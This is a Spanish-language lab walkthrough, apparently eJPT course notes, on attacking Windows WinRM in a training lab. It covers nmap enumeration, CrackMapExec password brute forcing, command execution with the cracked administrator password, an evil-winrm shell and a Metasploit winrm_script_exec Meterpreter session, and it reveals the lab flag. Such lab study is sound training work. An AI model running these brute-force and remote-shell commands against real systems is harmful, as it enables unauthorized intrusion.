---
title: "Explotación de WinRM en Windows (WinRM)"
aliases:
  - "WinRM"
  - "WinRM Exploitation with Metasploit y Evil-WinRM"
course: eJPT
module: "2. Host & Network Penetration Testing"
type: lab
tags:
  - ine/ejpt/windows
  - tipo/lab
lang: es
---

# 🔬 WinRM

← [Inicio](../../../../README.md) / [eJPT](../../../README.md) / [Ataques a sistemas](../../1-system-attack.md) / [Windows Attacks](../windows-attacks.md) / **WinRM**

## Lab 1

> [!example] 🔬 [WinRM: Exploitation with Metasploit](https://attackdefense.com/challengedetails?cid=2026)
> - IP objetivo: `10.4.30.175`
> - Explotación de **WinRM**
> - Diccionarios a utilizar:
>   - `/usr/share/metasploit-framework/data/wordlists/common_users.txt`
>   - `/usr/share/metasploit-framework/data/wordlists/unix_passwords.txt`

### Enumeración

```bash
ping 10.4.30.175

nmap --top-ports 7000 10.4.30.175
```

```bash
PORT     STATE SERVICE
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
5985/tcp open  wsman
```

```bash
nmap -sV -p 5985 10.4.30.175
```

```bash
PORT     STATE SERVICE VERSION
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```

![nmap](assets/image-20230315000010576.png)

### Fuerza bruta con CrackMapExec

- Usa la herramienta [`crackmapexec`](https://www.kali.org/tools/crackmapexec/) para confirmar que WinRM está ejecutándose en el puerto `5985`:

```bash
crackmapexec
```

```bash
crackmapexec winrm 10.4.30.175 -u administrator -p /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
```

![crackmapexec WinRM](assets/image-20230315000524275.png)

- Ejecuta comandos específicos de Windows:

```bash
crackmapexec winrm 10.4.30.175 -u administrator -p tinkerbell -x "whoami"
crackmapexec winrm 10.4.30.175 -u administrator -p tinkerbell -x "systeminfo"
```

![crackmapexec WinRM](assets/image-20230315000751847.png)

### Shell con evil-WinRM

- Obtén una sesión de consola de comandos usando la herramienta `evil-winrm`:

```bash
evil-winrm.rb -u administrator -p 'tinkerbell' -i 10.4.30.175
```

![evil-winrm](assets/image-20230315001019987.png)

### Sesión de Meterpreter

```bash
msfconsole
```

```bash
search winrm_script
use exploit/windows/winrm/winrm_script_exec
set RHOSTS 10.4.30.175
set USERNAME administrator
set PASSWORD tinkerbell
set FORCE_VBS true
exploit
```

![Metasploit winrm_script_exec](assets/image-20230315001646402.png)

> [!success]- Revelar Flag 🚩
> `3c716f95616eec677a7078f92657a230`
>
> ![](assets/image-20230315001135557.png)
